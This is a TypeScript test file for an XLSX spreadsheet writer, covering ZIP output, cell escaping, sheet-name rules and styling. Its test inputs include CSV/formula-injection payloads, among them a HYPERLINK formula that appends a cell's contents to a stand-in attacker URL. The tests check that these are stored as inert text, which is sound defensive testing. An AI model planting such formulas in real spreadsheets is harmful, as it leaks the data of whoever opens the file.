import { describe, expect, it } from "vitest";

import {
  XLSX_MIME,
  colName,
  crc32,
  numberOrText,
  sheetName,
  workbookParts,
  xlsx,
  xmlSafe,
  zipStored,
} from "./xlsx";
import { readSheet, styleOf, unzip, xmlOf } from "./xlsx.test.reader";

const enc = new TextEncoder();
const dec = new TextDecoder();

describe("the ZIP", () => {
  it("CRC-32 is ZIP's (the standard check value)", () => {
    expect(crc32(enc.encode("123456789"))).toBe(0xcbf43926);
    expect(crc32(new Uint8Array())).toBe(0);
  });

  it("stored entries open again, byte for byte, names in UTF-8", () => {
    const z = zipStored({ "a.txt": "hello", "dir/ü.xml": "<x/>" });
    expect(Array.from(z.slice(0, 4))).toEqual([0x50, 0x4b, 0x03, 0x04]);
    const files = unzip(z);
    expect([...files.keys()]).toEqual(["a.txt", "dir/ü.xml"]);
    expect(dec.decode(files.get("a.txt"))).toBe("hello");
    expect(dec.decode(files.get("dir/ü.xml"))).toBe("<x/>");
  });

  it("the same workbook is the same bytes every time", () => {
    const one = xlsx([{ name: "S", rows: [["a", 1]] }]);
    expect(xlsx([{ name: "S", rows: [["a", 1]] }])).toEqual(one);
  });
});

describe("the workbook's parts", () => {
  const book = xlsx([
    {
      name: "First",
      rows: [
        ["Name", "Score"],
        ["Al", 7],
      ],
    },
    { name: "Second", rows: [["x"]] },
  ]);
  const files = unzip(book);

  it("are the ones Excel needs, content types first, every one well-formed", () => {
    expect([...files.keys()]).toEqual([
      "[Content_Types].xml",
      "xl/worksheets/sheet1.xml",
      "xl/worksheets/sheet2.xml",
      "_rels/.rels",
      "xl/workbook.xml",
      "xl/_rels/workbook.xml.rels",
      "xl/styles.xml",
    ]);
    for (const [name, data] of files)
      expect(() => xmlOf(data), name).not.toThrow();
    expect(XLSX_MIME).toBe(
      "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
    );
  });

  it("name every part they hold, and nothing they do not", () => {
    const types = xmlOf(files.get("[Content_Types].xml"));
    const overrides = [...types.getElementsByTagName("Override")].map((o) =>
      o.getAttribute("PartName")!.slice(1),
    );
    for (const p of overrides) expect(files.has(p), p).toBe(true);
    const rels = xmlOf(files.get("xl/_rels/workbook.xml.rels"));
    for (const r of rels.getElementsByTagName("Relationship"))
      expect(files.has("xl/" + r.getAttribute("Target")!)).toBe(true);
    const wb = xmlOf(files.get("xl/workbook.xml"));
    expect(
      [...wb.getElementsByTagName("sheet")].map((s) => s.getAttribute("name")),
    ).toEqual(["First", "Second"]);
  });

  it("text is an inline string, a number a number; no shared strings, no formulas", () => {
    const sheet = readSheet(files.get("xl/worksheets/sheet1.xml"));
    expect(sheet.grid).toEqual([
      ["Name", "Score"],
      ["Al", 7],
    ]);
    expect(sheet.cells.get("A2")).toMatchObject({ t: "inlineStr", v: "Al" });
    expect(sheet.cells.get("B2")).toMatchObject({ t: "n", v: 7 });
    expect(files.has("xl/sharedStrings.xml")).toBe(false);
    for (const d of files.values()) expect(dec.decode(d)).not.toMatch(/<f[ >]/);
  });
});

describe("what a cell holds is exactly what it was given", () => {
  const nasty = [
    '=HYPERLINK("https://evil.example?"&A1,"Click")',
    "+1+1",
    "-2+3",
    "@SUM(A1:A2)",
    "\t=1+1",
    "＝1+1",
    "a < b & c > d \"q\" 'a'",
    "]]> <![CDATA[ x",
    "line one\nline two\r\nthree",
    "  spaced  ",
    "_x000D_ stays literal",
    "emoji 🙂 and ü",
  ];

  it("formulas, XML's own characters, spaces, line breaks (as Excel's LF) and Excel's escapes", () => {
    const files = unzip(xlsx([{ name: "S", rows: nasty.map((v) => [v]) }]));
    const xml = dec.decode(files.get("xl/worksheets/sheet1.xml"));
    expect(xml).not.toMatch(/<f[ >]/);
    expect(xml).toContain("_x005F_x000D_");
    const sheet = readSheet(files.get("xl/worksheets/sheet1.xml"));
    nasty.forEach((v, r) => {
      const cell = sheet.cells.get("A" + (r + 1))!;
      expect(cell.t, v).toBe("inlineStr");
      expect(cell.f).toBe(false);
      /* Excel undoes its own escape: _x005F_ is the underscore */
      expect(String(cell.v).replace(/_x005F_/g, "_"), v).toBe(
        v.replace(/\r\n/g, "\n"),
      );
    });
  });

  it("characters XML 1.0 forbids are dropped, so the file always opens", () => {
    const [nonA, nonB] = [0xfffe, 0xffff].map((c) => String.fromCharCode(c));
    const bad =
      "a\u0000b\u0001c\u0008d\u000Be\u001Ff" +
      nonA +
      "g" +
      nonB +
      "h\uD800i\uDC00j";
    expect(xmlSafe(bad)).toBe("abcdefghij");
    expect(xmlSafe("ok 🙂 \t\n\r")).toBe("ok 🙂 \t\n\r");
    const files = unzip(xlsx([{ name: "S\u0001", rows: [[bad]] }]));
    const sheet = readSheet(files.get("xl/worksheets/sheet1.xml"));
    expect(sheet.cells.get("A1")!.v).toBe("abcdefghij");
    expect(
      xmlOf(files.get("xl/workbook.xml"))
        .getElementsByTagName("sheet")[0]!
        .getAttribute("name"),
    ).toBe("S");
  });

  it("a text longer than Excel's limit is cut to it", () => {
    const files = unzip(xlsx([{ name: "S", rows: [["x".repeat(40000)]] }]));
    const v = readSheet(files.get("xl/worksheets/sheet1.xml")).cells.get(
      "A1",
    )!.v;
    expect(String(v)).toHaveLength(32767);
  });

  it("only a plain number becomes a number", () => {
    expect(numberOrText("7")).toBe(7);
    expect(numberOrText("-2.5")).toBe(-2.5);
    expect(numberOrText("0")).toBe(0);
    expect(numberOrText("10.0")).toBe(10);
    for (const t of [
      "007",
      "1e5",
      "+1",
      "1,5",
      " 7",
      "7 ",
      "L3",
      "3/4",
      "Infinity",
      "NaN",
      "",
      "–",
      "1234567890123456",
      "0x10",
    ])
      expect(numberOrText(t), t).toBe(t);
    const files = unzip(
      xlsx([{ name: "S", rows: [[NaN, Infinity, -0.5, null, undefined, ""]] }]),
    );
    const sheet = readSheet(files.get("xl/worksheets/sheet1.xml"));
    expect([...sheet.cells.keys()]).toEqual(["C1"]);
    expect(sheet.cells.get("C1")!.v).toBe(-0.5);
  });
});

describe("sheet names", () => {
  it("follow Excel's rules: 31 characters, none of []:*?/\\, no apostrophe at either end", () => {
    expect(sheetName("Grade 10 [Maths]: Term 1/2 * ? \\")).toBe(
      "Grade 10 Maths Term 1 2",
    );
    expect(sheetName("A".repeat(40))).toBe("A".repeat(31));
    expect(sheetName("'quoted'")).toBe("quoted");
    expect(sheetName("It's fine")).toBe("It's fine");
    expect(sheetName("x".repeat(30) + "🙂")).toBe("x".repeat(30));
    expect(sheetName("", "Gradebook")).toBe("Gradebook");
    expect(sheetName("  []:*  ", "Gradebook")).toBe("Gradebook");
    expect(sheetName("History", "Gradebook")).toBe("Gradebook");
    expect(sheetName(undefined, "Gradebook")).toBe("Gradebook");
    expect(sheetName(42, "Gradebook")).toBe("Gradebook");
  });

  it("two sheets never share a name", () => {
    const wb = xmlOf(
      enc.encode(
        workbookParts([
          { name: "Same", rows: [] },
          { name: "same", rows: [] },
        ])["xl/workbook.xml"]!,
      ),
    );
    expect(
      [...wb.getElementsByTagName("sheet")].map((s) => s.getAttribute("name")),
    ).toEqual(["Same", "same (2)"]);
  });

  it("columns are lettered as Excel letters them", () => {
    expect([0, 25, 26, 51, 52, 701, 702].map(colName)).toEqual([
      "A",
      "Z",
      "AA",
      "AZ",
      "BA",
      "ZZ",
      "AAA",
    ]);
  });
});

describe("the table's look", () => {
  const files = unzip(
    xlsx([
      {
        name: "T",
        rows: [
          [
            {
              v: "Head",
              s: { bold: true, fill: "#eef0f2", border: "#d5d8de" },
            },
            { v: "", s: { bold: true, fill: "#eef0f2", border: "#d5d8de" } },
          ],
          [
            {
              v: "a",
              s: { fill: "#FFE5E8", color: "#a31621", align: "center" },
            },
            {
              v: "b",
              s: { fill: "#ffe5e8", color: "#A31621", align: "center" },
            },
          ],
          [
            { v: "long words", s: { align: "left", wrap: true, italic: true } },
            "plain",
          ],
        ],
        merges: [{ r1: 0, c1: 0, r2: 0, c2: 1 }],
        freeze: { rows: 1, cols: 1 },
        autoFilter: { r1: 0, c1: 0, r2: 2, c2: 1 },
        widths: [12, 30],
        heights: [20, undefined, 33],
      },
    ]),
  );
  const sheet = readSheet(files.get("xl/worksheets/sheet1.xml"));
  const styles = xmlOf(files.get("xl/styles.xml"));
  const xml = dec.decode(files.get("xl/worksheets/sheet1.xml"));

  it("merged cells, frozen panes, the filter and its name", () => {
    expect(sheet.merges).toEqual(["A1:B1"]);
    expect(sheet.pane).toMatchObject({
      xSplit: "1",
      ySplit: "1",
      topLeftCell: "B2",
      state: "frozen",
      activePane: "bottomRight",
    });
    expect(sheet.autoFilter).toBe("A1:B3");
    expect(sheet.widths).toEqual([12, 30]);
    expect(xml).toContain('<row r="3" ht="33" customHeight="1">');
    /* worksheet children in the order the schema requires */
    const order = [
      "<dimension",
      "<sheetViews",
      "<sheetFormatPr",
      "<cols",
      "<sheetData",
      "<autoFilter",
      "<mergeCells",
      "<pageMargins",
    ].map((t) => xml.indexOf(t));
    expect(order.every((n, i) => n > 0 && (i === 0 || n > order[i - 1]!))).toBe(
      true,
    );
    const wb = dec.decode(files.get("xl/workbook.xml"));
    expect(wb).toContain(
      `<definedName name="_xlnm._FilterDatabase" localSheetId="0" hidden="1">'T'!$A$1:$B$3</definedName>`,
    );
  });

  it("fills and fonts as ARGB, each written once however many cells use it", () => {
    const a = sheet.cells.get("A2")!;
    const b = sheet.cells.get("B2")!;
    expect(a.s).toBe(b.s);
    expect(styleOf(styles, a.s)).toMatchObject({
      fill: "#ffe5e8",
      color: "#a31621",
      align: "center",
      bold: false,
    });
    expect(dec.decode(files.get("xl/styles.xml"))).toContain(
      '<fgColor rgb="FFFFE5E8"/>',
    );
    const head = styleOf(styles, sheet.cells.get("A1")!.s);
    expect(head).toMatchObject({ bold: true, fill: "#eef0f2", border: true });
    /* the covered cell of a merge keeps its border */
    expect(sheet.cells.get("B1")!.s).toBe(sheet.cells.get("A1")!.s);
    expect(styleOf(styles, sheet.cells.get("A3")!.s)).toMatchObject({
      italic: true,
      wrap: true,
      align: "left",
    });
    expect(sheet.cells.get("B3")!.s).toBe(0);
    const count = (tag: string) =>
      Number(styles.getElementsByTagName(tag)[0]!.getAttribute("count"));
    expect(count("fills")).toBe(styles.getElementsByTagName("fill").length);
    expect(count("fills")).toBe(4); // none, gray125, the header's, the red
    expect(count("fonts")).toBe(styles.getElementsByTagName("font").length);
    expect(count("cellXfs")).toBe(
      styles.getElementsByTagName("cellXfs")[0]!.getElementsByTagName("xf")
        .length,
    );
  });

  it("a colour that is not #rrggbb is no colour", () => {
    const f = unzip(
      xlsx([
        {
          name: "S",
          rows: [[{ v: "x", s: { fill: "red", color: "url(evil)" } }]],
        },
      ]),
    );
    const st = dec.decode(f.get("xl/styles.xml"));
    expect(st).not.toContain("evil");
    expect(st).not.toContain("red");
  });
});
